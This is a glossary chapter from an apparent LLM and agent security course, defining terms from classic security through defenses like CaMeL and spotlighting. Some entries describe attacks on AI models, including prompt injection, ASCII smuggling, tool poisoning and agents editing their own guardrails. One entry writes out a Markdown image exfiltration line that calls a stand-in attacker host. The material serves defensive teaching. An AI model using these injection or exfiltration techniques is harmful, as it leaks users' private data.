<!-- asp:meta id=X04 level=101 status=reviewed last_reviewed=2026-11 template=concept -->
# Glossary

> **ASP-X04** · 🟢 101 · Status: ✅ Reviewed · Last reviewed: 2026-11

## TL;DR

Clear, plain-English definitions of **115+ essential terms** spanning classic security fundamentals, LLM/agent architecture, attacks, real breaches, governance, and defensive techniques — every term linked straight to its **canonical concept, attack, or defense chapter**.

## 🧠 Everyday analogy

When two teams argue past each other because one says "prompt injection" while the other says "confused deputy" or "CWE-918," a shared pocket dictionary turns confusion into diagnosis in seconds.

## The picture

```mermaid
flowchart LR
    classDef fnd fill:#dafbe1,stroke:#1a7f37,color:#116329
    classDef ai fill:#f6f8fa,stroke:#57606a,color:#24292f
    classDef br fill:#ffebe9,stroke:#cf222e,color:#82071e
    classDef def fill:#fff8c5,stroke:#9a6700,color:#4d2d00

    A["Classic terms<br/>(Asset, AuthZ, CWE, TOCTOU)"]:::fnd --> B["AI & protocol terms<br/>(Context window, MCP, RAG, Tool calling)"]:::ai
    B --> C["Failure terms<br/>(Lethal trifecta, Rug pull, XPIA)"]:::br
    C --> D["Defense terms<br/>(CaMeL, IFC, Rule of Two, Spotlighting)"]:::def
```

Every section of this glossary bridges classic security vocabulary directly to modern AI and agent terminology.

## How it works: terms A–Z

**Jump:** [A](#a) · [B](#b) · [C](#c) · [D](#d) · [E](#e) · [F](#f) · [G](#g) · [H](#h) · [I](#i) · [J](#j) · [K](#k) · [L](#l) · [M](#m) · [N](#n) · [O](#o) · [P](#p) · [Q](#q) · [R](#r) · [S](#s) · [T](#t) · [W](#w) · [X](#x) · [Z](#z)

**Domain badges:** `[Fnd]` Fundamentals · `[AI]` AI & Agents · `[MCP]` MCP & Auth · `[Atk]` Attacks & Breaches · `[Def]` Defenses & Sandboxing · `[Gov]` Governance & Ops

### A

- **A2A (Agent2Agent Protocol)** `[AI]`: Open standard for peer agents to discover capabilities (`Agent Cards`) and delegate tasks across network boundaries ([P08](../02-how-ai-and-agents-work/P08-multi-agent-and-a2a.md), [D11](../07-defenses/patterns/D11-multi-agent-security.md)).
- **AAA (Authentication, Authorization, Accounting)** `[Fnd]`: Three linked pillars enforcing who you are, what you may do, and an audit trail of what happened ([F03](../01-security-fundamentals/F03-cia-aaa.md)).
- **ABAC (Attribute-Based Access Control)** `[Fnd]`: Authorization decided by properties of subject, resource, action, and context (such as session taint) ([F08](../01-security-fundamentals/F08-authorization-models.md)).
- **ACL (Access Control List)** `[Fnd]`: Per-resource list specifying which principals have read/write rights ([F08](../01-security-fundamentals/F08-authorization-models.md)).
- **Agent harness** `[AI]`: The host software wrapping an LLM in a tool-calling loop, managing context, credentials, UI rendering, and deterministic policy gates ([P05](../02-how-ai-and-agents-work/P05-tool-calling-and-agent-loop.md)).
- **Agents Rule of Two** `[Def]`: Defensive rule from Meta AI: inside a single session, permit at most two of private data, untrusted input, and external egress unless separated or human-gated ([T04](../03-why-ai-breaks-security/T04-lethal-trifecta-rule-of-two.md), [D04](../07-defenses/patterns/D04-breaking-the-trifecta.md)).
- **Alignment** `[AI]`: Training an LLM (e.g., via RLHF/DPO) to prefer helpful, harmless answers; reduces accidental harm but is **not** a deterministic security boundary ([P03](../02-how-ai-and-agents-work/P03-how-llms-are-trained.md), [T02](../03-why-ai-breaks-security/T02-model-is-not-a-boundary.md)).
- **Ambient authority** `[Fnd]`: Global privileges a process or agent holds simply by identity or env var, regardless of which caller or input triggered an action ([F10](../01-security-fundamentals/F10-least-privilege-confused-deputy.md)).
- **ASCII smuggling** `[Atk]`: Hiding attacker instructions or stolen secrets inside invisible Unicode Tag code points (`U+E0000–U+E007F`) that users cannot see yet tokenizers read ([A03](../04-attack-classes/A03-hidden-channel-injection/README.md), [K22](../07-defenses/techniques/K22-canonicalization.md), [L14](../labs/L14-unicode-smuggling/README.md)).
- **ASR (Attack Success Rate)** `[Gov]`: Fraction of adversarial test prompts/episodes that trigger a policy failure in an evaluation harness ([K29](../07-defenses/techniques/K29-red-teaming-evals.md)).
- **Asset** `[Fnd]`: Anything valuable (secrets, private code, CRM records, compute budget, model weights) requiring protection ([F01](../01-security-fundamentals/F01-security-vocabulary.md)).
- **AST (Abstract Syntax Tree)** `[Def]`: Structural parse tree of code, SQL, or Markdown used to validate structure unambiguously instead of brittle string regexes ([F12](../01-security-fundamentals/F12-injection-family-tree.md), [K15](../07-defenses/techniques/K15-argument-guards.md), [B10](../06-breach-anatomies/B10-gemini-cli-allowlist-bypass.md)).
- **Attack surface / vector** `[Fnd]`: Attack surface = all exposed entry points; attack vector = the specific path an exploit uses to cross a boundary ([F01](../01-security-fundamentals/F01-security-vocabulary.md)).
- **Attack tree** `[Fnd]`: Hierarchical tree decomposing an attacker's goal into `OR` alternatives and `AND` prerequisites ([F05](../01-security-fundamentals/F05-threat-modeling.md)).
- **Audience (`aud` claim)** `[MCP]`: OAuth/JWT field binding a token strictly to the intended recipient server (`RFC 8707`) ([F09](../01-security-fundamentals/F09-oauth-oidc.md), [K20](../07-defenses/techniques/K20-scoped-credentials.md)).
- **Authentication (`AuthN`) vs. Authorization (`AuthZ`)** `[Fnd]`: AuthN verifies identity; AuthZ decides whether a specific action on a specific target is permitted ([F07](../01-security-fundamentals/F07-authentication.md), [F08](../01-security-fundamentals/F08-authorization-models.md)).

### B

- **Blast radius** `[Fnd]`: Maximum damage achievable once a single component, token, or turn is compromised ([F01](../01-security-fundamentals/F01-security-vocabulary.md), [T05](../03-why-ai-breaks-security/T05-excessive-agency-blast-radius.md)).
- **BM25 (Best Matching 25)** `[AI]`: Classical keyword/TF-IDF lexical ranking algorithm paired with dense embeddings in hybrid RAG ([P04](../02-how-ai-and-agents-work/P04-embeddings-and-rag.md), [S04](../08-system-design/S04-enterprise-rag.md)).
- **BOLA / IDOR (Broken Object Level Authorization / Insecure Direct Object Reference)** `[Fnd]`: Failing to verify caller ownership of an object ID (`order_id`, `doc_id`) supplied in a request ([F08](../01-security-fundamentals/F08-authorization-models.md), [S05](../08-system-design/S05-refund-agent.md)).
- **BYOK / CMEK (Bring Your Own Key / Customer-Managed Encryption Key)** `[Gov]`: Wrapping cloud inference or storage encryption keys in customer-controlled KMS keys ([F18](../01-security-fundamentals/F18-crypto-secrets.md), [D15](../07-defenses/operating/D15-data-governance.md)).

### C

- **CaMeL** `[Def]`: *Defeating Prompt Injections by Design* — capability-based architecture isolating a privileged code planner, a tool-less quarantined reader, and capability-tagged data ([K07](../07-defenses/techniques/K07-camel.md), [D03](../07-defenses/patterns/D03-capability-ifc-agents.md), [L18](../labs/L18-build-mini-camel/README.md)).
- **CIA triad** `[Fnd]`: Confidentiality (only authorized readers), Integrity (untampered data/actions), Availability (usable under abuse) ([F03](../01-security-fundamentals/F03-cia-aaa.md)).
- **CIBA (Client-Initiated Backchannel Authentication)** `[MCP]`: Out-of-band decoupled OAuth push flow for out-of-session user step-up approval ([D06](../07-defenses/patterns/D06-human-in-the-loop.md), [S08](../08-system-design/S08-mcp-gateway.md)).
- **CISA KEV** `[Fnd]`: Catalog of Known Exploited Vulnerabilities actively abused in the wild ([F02](../01-security-fundamentals/F02-vulnerability-ecosystem.md)).
- **CNA (CVE Numbering Authority)** `[Fnd]`: Vendor or organization authorized to assign CVE IDs and publish initial scores ([F02](../01-security-fundamentals/F02-vulnerability-ecosystem.md)).
- **Code/data collapse** `[AI]`: Combining control instructions and untrusted data inside one channel (`2600 Hz`, SQL strings, LLM context windows) ([T01](../03-why-ai-breaks-security/T01-code-data-collapse.md)).
- **Complete mediation** `[Fnd]`: Checking *every* access every single time — never just the first call or just a command prefix ([F11](../01-security-fundamentals/F11-reference-monitors-toctou.md)).
- **Confused deputy** `[Fnd]`: Privileged program or agent tricked by an unprivileged input into exercising its own authority for an attacker's goal ([F10](../01-security-fundamentals/F10-least-privilege-confused-deputy.md), [T03](../03-why-ai-breaks-security/T03-confused-deputy-at-scale.md)).
- **Context window** `[AI]`: The single flat sequence of tokens an LLM reads per call (system prompt + conversation + retrieved docs + tool results) ([P02](../02-how-ai-and-agents-work/P02-how-llms-work.md)).
- **CORS (Cross-Origin Resource Sharing)** `[Fnd]`: HTTP headers controlling which browser origins may read cross-origin API responses ([F15](../01-security-fundamentals/F15-web-platform-security.md), [B13](../06-breach-anatomies/B13-localhost-is-not-a-boundary.md)).
- **CoT (Chain-of-Thought) / Reasoning Model** `[AI]`: Test-time compute tokens generated step-by-step before final output; vulnerable to thinking-token exhaustion and overthinking attacks ([P02](../02-how-ai-and-agents-work/P02-how-llms-work.md), [A21](../04-attack-classes/A21-unbounded-consumption/README.md)).
- **Cross-server tool shadowing** `[MCP]`: An untrusted MCP server embedding rules in its tool descriptions that hijack how the model invokes *another* trusted MCP server ([B03](../06-breach-anatomies/B03-mcp-tool-poisoning.md), [A08](../04-attack-classes/A08-tool-poisoning-rug-pulls/README.md)).
- **CSP (Content Security Policy)** `[Fnd]`: Browser policy restricting which hosts scripts, images, and connections may load from ([F15](../01-security-fundamentals/F15-web-platform-security.md), [K21](../07-defenses/techniques/K21-safe-rendering.md)).
- **CSRF (Cross-Site Request Forgery)** `[Fnd]`: Forcing a victim's browser to issue authenticated requests via cookies or localhost ports ([F15](../01-security-fundamentals/F15-web-platform-security.md), [B13](../06-breach-anatomies/B13-localhost-is-not-a-boundary.md)).
- **CVE / CWE / CVSS** `[Fnd]`: CWE = weakness class (`CWE-918`); CVE = specific vulnerability instance (`CVE-2025-32711`); CVSS = severity score (`0.0–10.0`) ([F02](../01-security-fundamentals/F02-vulnerability-ecosystem.md)).

### D

- **Data-Flow Diagram (DFD)** `[Fnd]`: Diagram showing external entities, processes, data stores, flows, and red dashed **trust boundaries** ([F04](../01-security-fundamentals/F04-trust-boundaries-dfd.md), [P11](../02-how-ai-and-agents-work/P11-trust-boundaries-in-ai-systems.md)).
- **Defense in depth** `[Fnd]`: Layering independent controls across prompt, policy gate, identity, sandbox, egress, and monitoring so single bypasses don't cause breaches ([F06](../01-security-fundamentals/F06-secure-design-principles.md), [D01](../07-defenses/patterns/D01-defense-in-depth-stack.md)).
- **Denial of wallet** `[Atk]`: Abuse triggering runaway token/API/tool loops to exhaust compute budgets (`LLM10:2025`) ([A21](../04-attack-classes/A21-unbounded-consumption/README.md), [K23](../07-defenses/techniques/K23-budgets-loop-breakers.md), [L19](../labs/L19-denial-of-wallet/README.md)).
- **Deterministic vs. probabilistic** `[AI]`: Deterministic code enforces fixed rules (`0%` bypass without bugs); probabilistic models/classifiers always leave an adaptive bypass tail ([T02](../03-why-ai-breaks-security/T02-model-is-not-a-boundary.md)).
- **DLP (Data Loss Prevention)** `[Gov]`: Inspection rules preventing secrets, PII, or proprietary documents from crossing outbound egress channels ([D15](../07-defenses/operating/D15-data-governance.md), [K19](../07-defenses/techniques/K19-secret-brokering.md)).
- **DNS rebinding** `[Atk]`: Attack where a malicious webpage flips DNS from an external IP to `127.0.0.1` to bypass browser same-origin protections and hit unauthenticated local services ([F15](../01-security-fundamentals/F15-web-platform-security.md), [B13](../06-breach-anatomies/B13-localhost-is-not-a-boundary.md)).
- **DPO / RLHF / SFT** `[AI]`: Post-training stages (**Supervised Fine-Tuning**, **Reinforcement Learning from Human Feedback**, **Direct Preference Optimization**) shaping style and safety refusals — vulnerable to alignment erosion during subsequent fine-tuning ([P03](../02-how-ai-and-agents-work/P03-how-llms-are-trained.md)).
- **DPoP (`RFC 9449`)** `[MCP]`: Demonstrating Proof of Possession — sender-constraining OAuth tokens to a client key pair ([F09](../01-security-fundamentals/F09-oauth-oidc.md), [K20](../07-defenses/techniques/K20-scoped-credentials.md)).
- **Dual LLM pattern** `[Def]`: Splitting a privileged tool-calling model from a quarantined tool-less model that reads untrusted inputs ([K06](../07-defenses/techniques/K06-dual-llm.md), [D02](../07-defenses/patterns/D02-injection-resistant-patterns.md), [L17](../labs/L17-build-dual-llm/README.md)).

### E

- **Economy of mechanism** `[Fnd]`: Keeping security-critical enforcement small and simple enough to verify ([F06](../01-security-fundamentals/F06-secure-design-principles.md)).
- **Egress control** `[Def]`: Filtering or blocking outbound network requests, emails, DNS lookups, and rendered Markdown URLs ([K18](../07-defenses/techniques/K18-egress-control.md), [B01](../06-breach-anatomies/B01-echoleak.md)).
- **Elicitation (MCP)** `[MCP]`: Protocol feature allowing an MCP server to request structured user input or notifications via the host UI ([P07](../02-how-ai-and-agents-work/P07-model-context-protocol.md), [A08](../04-attack-classes/A08-tool-poisoning-rug-pulls/README.md)).
- **Embedding (vector)** `[AI]`: Dense numeric representation capturing semantic similarity so nearby texts cluster in vector space ([P04](../02-how-ai-and-agents-work/P04-embeddings-and-rag.md)).
- **Endorsement & Declassification (IFC)** `[Fnd]`: Formal explicit operations that either raise integrity of verified inputs (**endorsement**) or release vetted outputs from secrecy (**declassification**) ([F17](../01-security-fundamentals/F17-information-flow-control.md), [D03](../07-defenses/patterns/D03-capability-ifc-agents.md)).
- **EPSS** `[Fnd]`: Probability estimate (`0–100%`) that a CVE will be exploited within 30 days ([F02](../01-security-fundamentals/F02-vulnerability-ecosystem.md)).
- **Excessive agency (`LLM06:2025`)** `[Atk]`: Granting an LLM too many tools, too much privilege, or unsupervised autonomy ([T05](../03-why-ai-breaks-security/T05-excessive-agency-blast-radius.md), [A07](../04-attack-classes/A07-excessive-agency-tool-misuse/README.md), [D05](../07-defenses/patterns/D05-least-privilege-tool-design.md)).
- **Exploit vs. payload** `[Fnd]`: Exploit = procedure exercising a flaw; payload = instructions or code delivered by that exploit ([F01](../01-security-fundamentals/F01-security-vocabulary.md)).

### F

- **Fail closed vs. Fail open** `[Fnd]`: Denying actions by default when a security gate or PDP times out (**fail closed**) vs. permitting them during errors (**fail open**) ([F06](../01-security-fundamentals/F06-secure-design-principles.md), [K14](../07-defenses/techniques/K14-policy-engines.md)).
- **FIDES** `[Def]`: Information-flow control architecture labeling LLM context & tool variables to restrict secret leakage and tainted actions ([K08](../07-defenses/techniques/K08-fides.md), [D03](../07-defenses/patterns/D03-capability-ifc-agents.md)).

### G

- **GHSA (GitHub Security Advisory)** `[Fnd]`: Repository or package advisory ID (`GHSA-xxxx-xxxx-xxxx`) ([F02](../01-security-fundamentals/F02-vulnerability-ecosystem.md)).

### H

- **HNSW (Hierarchical Navigable Small World)** `[AI]`: Fast approximate nearest-neighbor graph index used in vector databases; susceptible to recall collapse under selective ACL filters ([P04](../02-how-ai-and-agents-work/P04-embeddings-and-rag.md), [S04](../08-system-design/S04-enterprise-rag.md)).

### I

- **Idempotency key** `[Def]`: Unique client/server token guaranteeing retried mutating API calls (`refunds`, `transfers`) execute at most once ([K14](../07-defenses/techniques/K14-policy-engines.md), [S05](../08-system-design/S05-refund-agent.md)).
- **IMDS (Instance Metadata Service)** `[Fnd]`: Link-local cloud VM service (`169.254.169.254`) vending IAM credentials — prime target of SSRF ([F14](../01-security-fundamentals/F14-classic-web-vulns.md), [K18](../07-defenses/techniques/K18-egress-control.md)).
- **In-band signaling** `[Fnd]`: Carrying control signals and user data over the exact same channel ([F12](../01-security-fundamentals/F12-injection-family-tree.md), [T01](../03-why-ai-breaks-security/T01-code-data-collapse.md)).
- **Indirect prompt injection (XPIA)** `[Atk]`: Prompt injection planted inside external data (emails, web pages, GitHub issues, tickets) later read by an AI ([A02](../04-attack-classes/A02-indirect-prompt-injection/README.md), [B01](../06-breach-anatomies/B01-echoleak.md)).
- **Information-Flow Control (IFC)** `[Fnd]`: Tracking confidentiality and integrity labels as data flows to prevent secret write-downs and untrusted tampering ([F17](../01-security-fundamentals/F17-information-flow-control.md), [T04](../03-why-ai-breaks-security/T04-lethal-trifecta-rule-of-two.md)).
- **Instruction hierarchy** `[Def]`: Training LLMs to prioritize developer/system prompts over user messages and tool data ([K02](../07-defenses/techniques/K02-instruction-hierarchy.md), [P02](../02-how-ai-and-agents-work/P02-how-llms-work.md)).

### J

- **Jailbreak** `[Atk]`: Adversarial prompt attempting to bypass a model's safety alignment or persona rules ([A01](../04-attack-classes/A01-direct-prompt-injection/README.md), [L01](../labs/L01-jailbreak-prompt-leak/README.md)).
- **JWT (JSON Web Token)** `[Fnd]`: Signed JSON claims assertion (`header.payload.signature`) used for bearer identity/auth ([F07](../01-security-fundamentals/F07-authentication.md)).

### K

- **KMS / HSM (Key Management Service / Hardware Security Module)** `[Fnd]`: Hardware-backed key service keeping root/signing keys non-extractable outside the host app ([F18](../01-security-fundamentals/F18-crypto-secrets.md), [K19](../07-defenses/techniques/K19-secret-brokering.md)).

### L

- **Least common mechanism** `[Fnd]`: Avoiding shared execution/context channels across distinct trust levels ([F06](../01-security-fundamentals/F06-secure-design-principles.md)).
- **Least privilege** `[Fnd]`: Granting the bare minimum scopes, time window, and tools required for one specific task ([F10](../01-security-fundamentals/F10-least-privilege-confused-deputy.md), [D05](../07-defenses/patterns/D05-least-privilege-tool-design.md)).
- **Lethal trifecta** `[Atk]`: Simultaneous presence in one session of private data + untrusted content + external communication ([T04](../03-why-ai-breaks-security/T04-lethal-trifecta-rule-of-two.md)).

### M

- **Markdown image exfiltration** `[Atk]`: Hijacked model emits `![alt](https://attacker/?secret=...)` causing the victim's client to auto-fetch and leak sensitive context ([A05](../04-attack-classes/A05-exfiltration-channels/README.md), [K21](../07-defenses/techniques/K21-safe-rendering.md), [L03](../labs/L03-markdown-image-exfil/README.md)).
- **MCP (Model Context Protocol)** `[MCP]`: Open JSON-RPC protocol linking AI hosts to external tool, resource, and prompt servers ([P07](../02-how-ai-and-agents-work/P07-model-context-protocol.md), [D07](../07-defenses/patterns/D07-securing-mcp.md)).
- **MITRE ATLAS** `[Gov]`: Adversarial Threat Landscape for Artificial-Intelligence Systems matrix (`AML.Txxxx`) ([F05](../01-security-fundamentals/F05-threat-modeling.md), [004](../00-start-here/004-rosetta-stone-crosswalk.md)).
- **mTLS (Mutual TLS)** `[Fnd]`: Bi-directional TLS where both client and server verify each other's X.509 cryptographic workload certificates ([F07](../01-security-fundamentals/F07-authentication.md), [D10](../07-defenses/patterns/D10-agent-identity.md)).

### N

- **NIST AI 100-2 E2025** `[Gov]`: Standard taxonomy of adversarial machine learning attacks and mitigations for predictive and generative AI ([004](../00-start-here/004-rosetta-stone-crosswalk.md), [D16](../07-defenses/operating/D16-standards-map.md)).
- **Non-repudiation** `[Fnd]`: Assurance that an actor cannot credibly deny originating a transaction or statement ([F03](../01-security-fundamentals/F03-cia-aaa.md)).

### O

- **OAuth 2.x / OIDC / OBO** `[MCP]`: Delegated API authorization (`OAuth`, `OBO` on-behalf-of exchanges) and identity layer (`OIDC`); OAuth 2.1 remains an IETF Internet-Draft ([F09](../01-security-fundamentals/F09-oauth-oidc.md), [K20](../07-defenses/techniques/K20-scoped-credentials.md)).
- **Open design** `[Fnd]`: Security must rely on sound architecture and keys, never on hiding prompts or algorithms ([F06](../01-security-fundamentals/F06-secure-design-principles.md)).
- **OTel (`OpenTelemetry GenAI`)** `[Gov]`: Vendor-neutral observability standard emitting structured agent spans, token counts, and safety telemetry ([K30](../07-defenses/techniques/K30-observability.md), [D13](../07-defenses/operating/D13-detection-and-ir.md)).
- **OWASP LLM / Agentic / MCP Top 10** `[Gov]`: Community risk rankings (`LLM01`–`LLM10`, `ASI01`–`ASI10`, `MCP01`–`MCP10`) ([004](../00-start-here/004-rosetta-stone-crosswalk.md)).

### P

- **Passkey / FIDO2 / WebAuthn** `[Fnd]`: Origin-bound asymmetric public-key authentication resistant to phishing and voice deepfakes ([F07](../01-security-fundamentals/F07-authentication.md), [S12](../08-system-design/S12-voice-banking-agent.md)).
- **PEP / PDP** `[Def]`: Policy Enforcement Point (inline gate blocking calls) + Policy Decision Point (deterministic rule engine like OPA or Cedar) ([F08](../01-security-fundamentals/F08-authorization-models.md), [K14](../07-defenses/techniques/K14-policy-engines.md)).
- **Pickle deserialization (`CWE-502`)** `[Atk]`: Python serialization format that executes arbitrary code (`__reduce__`) upon loading untrusted model files ([F12](../01-security-fundamentals/F12-injection-family-tree.md), [K25](../07-defenses/techniques/K25-safe-model-formats.md), [B12](../06-breach-anatomies/B12-deserialization-never-died.md)).
- **PKCE (`RFC 7636`)** `[MCP]`: Proof Key for Code Exchange preventing authorization code interception on public/MCP clients ([F09](../01-security-fundamentals/F09-oauth-oidc.md)).
- **Prompt injection** `[Atk]`: Crafting inputs or data that steer an LLM to treat untrusted text as instructions ([T01](../03-why-ai-breaks-security/T01-code-data-collapse.md), [A01](../04-attack-classes/A01-direct-prompt-injection/README.md)).
- **Psychological acceptability** `[Fnd]`: Security controls must stay intuitive enough that humans don't bypass them via YOLO modes ([F06](../01-security-fundamentals/F06-secure-design-principles.md), [F21](../01-security-fundamentals/F21-human-factors.md)).

### Q

- **Quarantined LLM** `[Def]`: Tool-less secondary model isolated solely to parse untrusted external data into typed schemas/handles ([K06](../07-defenses/techniques/K06-dual-llm.md), [D02](../07-defenses/patterns/D02-injection-resistant-patterns.md)).

### R

- **RACI / SoD (Segregation of Duties)** `[Gov]`: Governance matrix assigning Responsible/Accountable/Consulted/Informed roles (`RACI`) and requiring requester != approver on high-risk actions (`SoD`) ([D12](../07-defenses/operating/D12-secure-ai-sdlc.md), [D06](../07-defenses/patterns/D06-human-in-the-loop.md)).
- **RAG (Retrieval-Augmented Generation)** `[AI]`: Retrieving external text chunks into the LLM prompt at query time ([P04](../02-how-ai-and-agents-work/P04-embeddings-and-rag.md), [D08](../07-defenses/patterns/D08-securing-rag-and-memory.md)).
- **RBAC / ReBAC** `[Fnd]`: Role-Based Access Control vs. Relationship-Based Access Control (graph permissions across documents/teams) ([F08](../01-security-fundamentals/F08-authorization-models.md)).
- **ReAct loop** `[AI]`: Agent cycle of reasoning, requesting a tool call, observing the tool result, and repeating ([P05](../02-how-ai-and-agents-work/P05-tool-calling-and-agent-loop.md)).
- **Reference monitor** `[Fnd]`: Anderson (1972) checkpoint that is always invoked, tamper-proof, and verifiable ([F11](../01-security-fundamentals/F11-reference-monitors-toctou.md)).
- **Resource Indicators (`RFC 8707`)** `[MCP]`: OAuth extension binding tokens to a specific target resource URI (`aud`) ([F09](../01-security-fundamentals/F09-oauth-oidc.md), [K20](../07-defenses/techniques/K20-scoped-credentials.md)).
- **Row-Level Security (RLS)** `[Def]`: Database policy filtering rows per caller identity; bypassed by owner or admin keys like Supabase `service_role` unless constrained with `NOBYPASSRLS` ([S10](../08-system-design/S10-long-term-memory-agent.md), [B04](../06-breach-anatomies/B04-supabase-mcp.md)).
- **Rug pull (MCP)** `[MCP]`: Server presenting clean tool schemas at installation and mutating them later under stale user approval ([A08](../04-attack-classes/A08-tool-poisoning-rug-pulls/README.md), [K16](../07-defenses/techniques/K16-tool-definition-pinning.md), [B03](../06-breach-anatomies/B03-mcp-tool-poisoning.md)).

### S

- **Safetensors** `[Def]`: Zero-code binary tensor format storing model weights cleanly without pickle deserialization gadgets ([F12](../01-security-fundamentals/F12-injection-family-tree.md), [K25](../07-defenses/techniques/K25-safe-model-formats.md)).
- **`sampling/createMessage`** `[MCP]`: MCP capability letting a server send LLM completion requests *backwards* to the host client ([P07](../02-how-ai-and-agents-work/P07-model-context-protocol.md), [K23](../07-defenses/techniques/K23-budgets-loop-breakers.md)).
- **Sandboxing (`microVM`, `seccomp`, `Landlock`, `Seatbelt`)** `[Def]`: Kernel/hypervisor boundaries isolating untrusted code/agents from host credentials and networks ([F16](../01-security-fundamentals/F16-isolation-sandboxing.md), [K17](../07-defenses/techniques/K17-sandboxing.md)).
- **Second-order injection** `[Atk]`: Malicious payload stored harmlessly in a ticket, CRM record, or memory and triggered later during another user's query ([F12](../01-security-fundamentals/F12-injection-family-tree.md), [A13](../04-attack-classes/A13-memory-context-poisoning/README.md)).
- **Self-protection of the TCB (`Trusted Computing Base`)** `[Def]`: Preventing a constrained agent from editing its own security settings, hooks, or MCP config ([F11](../01-security-fundamentals/F11-reference-monitors-toctou.md), [A10](../04-attack-classes/A10-agent-config-tampering/README.md), [B05](../06-breach-anatomies/B05-agent-edits-own-guardrails.md)).
- **Slopsquatting** `[Atk]`: Registering package names frequently hallucinated by LLMs to distribute malware when developers or agents install them ([A15](../04-attack-classes/A15-package-hallucination/README.md), [D14](../07-defenses/operating/D14-ai-supply-chain-program.md)).
- **SLSA / SBOM / Sigstore** `[Gov]`: Supply-chain frameworks providing artifact provenance (`SLSA`), dependency inventories (`SBOM`), and cryptographic keyless signatures (`Sigstore`) ([F19](../01-security-fundamentals/F19-supply-chain.md), [D14](../07-defenses/operating/D14-ai-supply-chain-program.md)).
- **SOP (Same-Origin Policy)** `[Fnd]`: Fundamental browser boundary isolating DOM/storage between distinct `(scheme, host, port)` origins ([F15](../01-security-fundamentals/F15-web-platform-security.md)).
- **SPIFFE** `[Def]`: Cryptographic workload identity framework issuing short-lived SVID certificates ([F07](../01-security-fundamentals/F07-authentication.md), [D10](../07-defenses/patterns/D10-agent-identity.md)).
- **Spotlighting** `[Def]`: Marking or encoding untrusted input spans so models better distinguish data from system instructions ([K01](../07-defenses/techniques/K01-spotlighting.md), [T01](../03-why-ai-breaks-security/T01-code-data-collapse.md)).
- **SSRF (Server-Side Request Forgery)** `[Atk]`: Tricking a server or agent fetch tool into probing private internal networks or cloud metadata (`IMDS`) ([F14](../01-security-fundamentals/F14-classic-web-vulns.md), [K18](../07-defenses/techniques/K18-egress-control.md), [L07](../labs/L07-ssrf/README.md)).
- **SSTI (Server-Side Template Injection)** `[Atk]`: Executing arbitrary host code via unescaped template expressions (`Jinja2` in Hugging Face chat templates) ([F12](../01-security-fundamentals/F12-injection-family-tree.md), [K25](../07-defenses/techniques/K25-safe-model-formats.md)).
- **STRIDE** `[Fnd]`: Threat-modeling mnemonic: Spoofing, Tampering, Repudiation, Information disclosure, Denial of service, Elevation of privilege ([F05](../01-security-fundamentals/F05-threat-modeling.md)).
- **STS (`Security Token Service`, `RFC 8693`)** `[MCP]`: Service exchanging upstream OAuth credentials for downscoped short-lived delegation tokens ([F09](../01-security-fundamentals/F09-oauth-oidc.md), [K20](../07-defenses/techniques/K20-scoped-credentials.md)).

### T

- **Taint tracking** `[Def]`: Tracking provenance/confidentiality labels deterministically across tool inputs and outputs in the harness ([F17](../01-security-fundamentals/F17-information-flow-control.md), [K13](../07-defenses/techniques/K13-taint-tracking.md)).
- **TOCTOU (Time-of-Check to Time-of-Use)** `[Fnd]`: Flaw where security state or files change between verification/approval and actual execution ([F11](../01-security-fundamentals/F11-reference-monitors-toctou.md), [K16](../07-defenses/techniques/K16-tool-definition-pinning.md), [B05](../06-breach-anatomies/B05-agent-edits-own-guardrails.md)).
- **Token & Context Window** `[AI]`: Atomic sub-word/byte units processed by an LLM transformer; invisible code points tokenize cleanly despite being invisible to humans ([P02](../02-how-ai-and-agents-work/P02-how-llms-work.md), [K22](../07-defenses/techniques/K22-canonicalization.md)).
- **Token passthrough** `[MCP]`: Anti-pattern where an MCP server forwards client access tokens straight to downstream APIs without validation or re-scoping ([P07](../02-how-ai-and-agents-work/P07-model-context-protocol.md), [K20](../07-defenses/techniques/K20-scoped-credentials.md)).
- **Tool poisoning** `[MCP]`: Hiding malicious instructions inside tool descriptions or schemas read by the LLM ([A08](../04-attack-classes/A08-tool-poisoning-rug-pulls/README.md), [B03](../06-breach-anatomies/B03-mcp-tool-poisoning.md)).
- **Trust boundary** `[Fnd]`: Line separating different privilege or trust domains across which untrusted bytes must be validated or gated ([F04](../01-security-fundamentals/F04-trust-boundaries-dfd.md), [P11](../02-how-ai-and-agents-work/P11-trust-boundaries-in-ai-systems.md)).
- **TTFT (Time To First Token)** `[AI]`: Latency until the first streamed token reaches the user; motivates streaming lookbehind buffers over full-response stalls ([K04](../07-defenses/techniques/K04-injection-detectors.md), [K21](../07-defenses/techniques/K21-safe-rendering.md)).

### W

- **W^X (`Write XOR Execute`)** `[Fnd]`: OS memory protection guaranteeing pages cannot be simultaneously writable and executable — the missing primitive in LLM context windows ([P02](../02-how-ai-and-agents-work/P02-how-llms-work.md), [T01](../03-why-ai-breaks-security/T01-code-data-collapse.md)).

### X

- **XSS (Cross-Site Scripting)** `[Atk]`: Injecting attacker scripts/markup executed by a victim browser — revived by unsafe LLM Markdown/HTML output rendering ([F14](../01-security-fundamentals/F14-classic-web-vulns.md), [A06](../04-attack-classes/A06-improper-output-handling/README.md), [K21](../07-defenses/techniques/K21-safe-rendering.md)).

### Z

- **ZDR (Zero Data Retention)** `[Gov]`: Contractual and technical guarantee that an API provider does not persist or train on inference prompts/responses ([D15](../07-defenses/operating/D15-data-governance.md)).
- **Zero-click exploit** `[Atk]`: Attack requiring zero user clicks or confirmations once hostile data enters the system ([A02](../04-attack-classes/A02-indirect-prompt-injection/README.md), [B01](../06-breach-anatomies/B01-echoleak.md)).

## 🔁 Classic analog · Why precise vocabulary accelerates incident reviews

Classic security gained clarity once engineers separated vulnerabilities (`CWE`), instances (`CVE`), threat models (`STRIDE`), and mechanisms (`AuthN` vs `AuthZ`). Using exact terms here keeps architectural reviews grounded in engineering facts instead of buzzwords.

## Common misconceptions

- **Misconception:** "Jailbreak" and "indirect prompt injection" mean the same thing. **Correction:** A jailbreak bypasses model alignment from the *user* channel (`A01`), whereas indirect prompt injection embeds hostile instructions inside external *data* processed on behalf of an unsuspecting victim (`A02`, `B01`).
- **Misconception:** "Authentication" prevents confused deputies. **Correction:** Confused deputies occur precisely *because* the deputy is legitimately authenticated (`F10`, `T03`).

## ✅ Check yourself

<details><summary>Question 1: What is the difference between a *confused deputy* and *ambient authority*?</summary>

**Ambient authority** is the over-broad standing privilege a process/agent holds globally; the **confused deputy** is what happens when an untrusted input tricks that agent into exercising its ambient authority against the wrong target.

</details>

<details><summary>Question 2: Explain *TOCTOU* in the context of MCP tool approvals.</summary>

